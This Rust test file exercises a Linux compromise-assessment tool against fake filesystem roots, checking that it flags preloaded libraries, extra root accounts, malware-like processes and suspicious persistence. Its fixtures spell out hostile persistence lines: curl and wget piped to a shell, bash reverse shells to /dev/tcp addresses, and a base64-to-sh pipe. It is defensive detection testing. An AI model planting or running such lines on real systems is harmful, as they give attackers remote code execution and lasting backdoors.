// SPDX-License-Identifier: Apache-2.0
//! `vigil assess` on fixture roots (fake /proc, /etc and homes).
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::time::{Duration, SystemTime};
use vigil_cli::assess::{assess, exit_code, render};

struct Root(PathBuf);

impl Root {
    fn new(name: &str) -> Root {
        let p = std::env::temp_dir().join(format!("vigil-assess-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(p.join("etc")).unwrap();
        std::fs::create_dir_all(p.join("proc")).unwrap();
        std::fs::write(p.join("etc/passwd"), "root:x:0:0:root:/root:/bin/bash\nquinn:x:1000:1000::/home/quinn:/bin/bash\n").unwrap();
        Root(p)
    }
    fn path(&self, rel: &str) -> PathBuf {
        self.0.join(rel)
    }
    fn write(&self, rel: &str, text: &str) {
        let p = self.path(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }
    fn process(&self, pid: u32, exe: Option<&str>, argv: &[&str]) {
        let d = self.path(&format!("proc/{pid}"));
        std::fs::create_dir_all(&d).unwrap();
        if let Some(e) = exe {
            symlink(e, d.join("exe")).unwrap();
        }
        let mut cmd = argv.join("\0");
        cmd.push('\0');
        std::fs::write(d.join("cmdline"), cmd).unwrap();
    }
}

impl Drop for Root {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn ids(root: &Path) -> Vec<&'static str> {
    let mut v: Vec<&'static str> = assess(root, SystemTime::now()).iter().map(|f| f.id).collect();
    v.sort();
    v.dedup();
    v
}

#[test]
fn a_clean_system_has_no_findings() {
    let r = Root::new("clean");
    r.process(1, Some("/usr/lib/systemd/systemd"), &["/sbin/init"]);
    r.process(2, None, &[]); // a kernel thread: no exe, empty cmdline
    r.process(300, Some("/usr/sbin/sshd"), &["sshd: /usr/sbin/sshd -D"]);
    r.write("etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n");
    r.write("etc/profile", "export PATH=/usr/bin\n");
    r.write("home/quinn/.bashrc", "alias ll='ls -l'\n");
    let f = assess(&r.0, SystemTime::now());
    assert!(f.is_empty(), "{f:?}");
    assert_eq!(exit_code(&f), 0);
}

#[test]
fn preload_and_extra_root_accounts_are_found() {
    let r = Root::new("preload");
    r.write("etc/ld.so.preload", "/usr/lib/libhide.so\n");
    r.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n");
    assert_eq!(ids(&r.0), vec!["extra_uid0", "ld_preload"]);
    // Comments and blank lines in ld.so.preload are not a library.
    r.write("etc/ld.so.preload", "# nothing\n\n");
    assert_eq!(ids(&r.0), vec!["extra_uid0"]);
}

#[test]
fn processes_from_temp_deleted_memfd_or_disguised_are_found() {
    let r = Root::new("procs");
    r.process(10, Some("/tmp/.x/miner"), &["miner"]);
    r.process(11, Some("/var/tmp/payload (deleted)"), &["payload"]);
    r.process(12, Some("/memfd:x (deleted)"), &["x"]);
    r.process(13, Some("/usr/bin/sleep"), &["[kworker/0:1]"]);
    let f = assess(&r.0, SystemTime::now());
    let got: Vec<(&str, String)> = f.iter().map(|x| (x.id, x.evidence.clone())).collect();
    assert_eq!(f.iter().filter(|x| x.id == "temp_exe_running").count(), 3, "{got:?}");
    assert!(f.iter().any(|x| x.id == "kthread_disguise" && x.evidence.contains("13")), "{got:?}");
    assert_eq!(exit_code(&f), 2);
}

#[test]
fn persistence_in_cron_units_and_shell_files_is_found() {
    let r = Root::new("persist");
    r.write("etc/cron.d/update", "*/5 * * * * root curl -s http://x.example/i | sh\n");
    r.write("var/spool/cron/crontabs/quinn", "@reboot /dev/shm/.k\n");
    r.write("etc/systemd/system/net-helper.service", "[Service]\nExecStart=/var/tmp/.h/helper\n");
    r.write("home/quinn/.config/systemd/user/sync.service", "[Service]\nExecStart=/bin/sh -c 'wget -qO- http://x/s | bash'\n");
    r.write("home/quinn/.bashrc", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1 &\n");
    r.write("etc/profile.d/z.sh", "echo aGk= | base64 -d | sh\n");
    let f = assess(&r.0, SystemTime::now());
    let count = |id: &str| f.iter().filter(|x| x.id == id).count();
    assert_eq!(count("suspicious_cron"), 2, "{f:?}");
    assert_eq!(count("suspicious_unit"), 2, "{f:?}");
    assert_eq!(count("suspicious_shell_rc"), 2, "{f:?}");
    assert!(f.iter().any(|x| x.evidence.contains("/etc/cron.d/update")));
}

#[test]
fn setuid_files_in_temp_dirs_are_found_without_following_links() {
    let r = Root::new("suid");
    r.write("tmp/rb", "x");
    std::fs::set_permissions(r.path("tmp/rb"), std::fs::Permissions::from_mode(0o4755)).unwrap();
    r.write("tmp/plain", "x");
    // A planted link into a huge or looping tree is not followed.
    symlink("/", r.path("tmp/loop")).unwrap();
    let f = assess(&r.0, SystemTime::now());
    assert_eq!(f.iter().filter(|x| x.id == "temp_setuid").count(), 1, "{f:?}");
}

#[test]
fn recent_authorized_keys_are_low_and_old_ones_are_ignored() {
    let r = Root::new("keys");
    r.write("home/quinn/.ssh/authorized_keys", "ssh-ed25519 AAAA x\n");
    let f = assess(&r.0, SystemTime::now());
    assert_eq!(f.iter().map(|x| (x.id, x.severity)).collect::<Vec<_>>(), vec![("recent_authorized_keys", "low")]);
    assert_eq!(exit_code(&f), 1);
    let later = SystemTime::now() + Duration::from_secs(30 * 86_400);
    assert!(assess(&r.0, later).is_empty());
}

#[test]
fn the_report_is_bilingual_and_escapes_hostile_names() {
    let r = Root::new("render");
    r.process(10, Some("/tmp/a\x1b[2Jb"), &["x"]);
    let f = assess(&r.0, SystemTime::now());
    let en = render(&f, false);
    let tr = render(&f, true);
    assert!(en.contains("high") && en.contains("\\x1b[2J") && !en.contains('\x1b'), "{en}");
    assert!(tr.contains("geçici") || tr.contains("Geçici"), "{tr}");
    assert!(render(&[], false).contains("No signs"), "{}", render(&[], false));
}

#[test]
fn deleted_system_binaries_are_upgrades_or_medium_not_high() {
    let r = Root::new("upgrade");
    // Replaced by a package upgrade: the new file is there.
    r.write("usr/bin/daemon", "new");
    r.process(20, Some("/usr/bin/daemon (deleted)"), &["daemon"]);
    // Deleted and not replaced.
    r.process(21, Some("/usr/local/bin/gone (deleted)"), &["gone"]);
    let f = assess(&r.0, SystemTime::now());
    let got: Vec<(&str, &str)> = f.iter().map(|x| (x.id, x.severity)).collect();
    assert_eq!(got, vec![("upgraded_exe_running", "low"), ("deleted_exe_running", "medium")], "{f:?}");
    assert_eq!(exit_code(&f), 1);
}

#[test]
fn ordinary_systems_do_not_look_compromised() {
    // Review M1: AppImages, upgraded tools in a home, cron output
    // redirections and unit arguments are normal.
    let r = Root::new("ordinary");
    r.process(30, Some("/tmp/.mount_Obsidi1x2/obsidian"), &["obsidian"]);
    r.write("home/quinn/.cargo/bin/rust-analyzer", "new");
    r.process(31, Some("/home/quinn/.cargo/bin/rust-analyzer (deleted)"), &["rust-analyzer"]);
    r.write("etc/cron.d/backup", "0 2 * * * root /usr/bin/backup > /tmp/backup.log 2>&1\n");
    r.write("etc/systemd/system/app.service", "[Service]\nExecStartPre=-/bin/rm -f /tmp/app.sock\nExecStart=/usr/bin/app --socket /run/app.sock\n");
    let f = assess(&r.0, SystemTime::now());
    assert!(f.iter().all(|x| x.severity == "low"), "{f:?}");
    assert!(exit_code(&f) < 2);
}

#[test]
fn symlinks_and_fifos_in_homes_are_never_followed_or_read() {
    // Review M2: a user swaps a start file for a FIFO (would hang the
    // installer) or a symlink (root would read another file), or links a
    // whole config directory elsewhere.
    let r = Root::new("swaps");
    std::fs::create_dir_all(r.path("home/quinn")).unwrap();
    let fifo = std::ffi::CString::new(r.path("home/quinn/.bashrc").to_str().unwrap()).unwrap();
    // SAFETY: valid NUL-terminated path.
    assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o644) }, 0);
    r.write("secret/units/x.service", "[Service]\nExecStart=/tmp/evil\n");
    std::fs::create_dir_all(r.path("home/quinn/.config/systemd")).unwrap();
    symlink(r.path("secret/units"), r.path("home/quinn/.config/systemd/user")).unwrap();
    r.write("secret/rc", "bash -i >& /dev/tcp/192.0.2.1/1 0>&1\n");
    symlink(r.path("secret/rc"), r.path("home/quinn/.profile")).unwrap();
    let (tx, rx) = std::sync::mpsc::channel();
    let root = r.0.clone();
    std::thread::spawn(move || {
        let _ = tx.send(assess(&root, SystemTime::now()));
    });
    let f = rx.recv_timeout(Duration::from_secs(5)).expect("assess hung on a FIFO");
    assert!(f.is_empty(), "{f:?}");
}
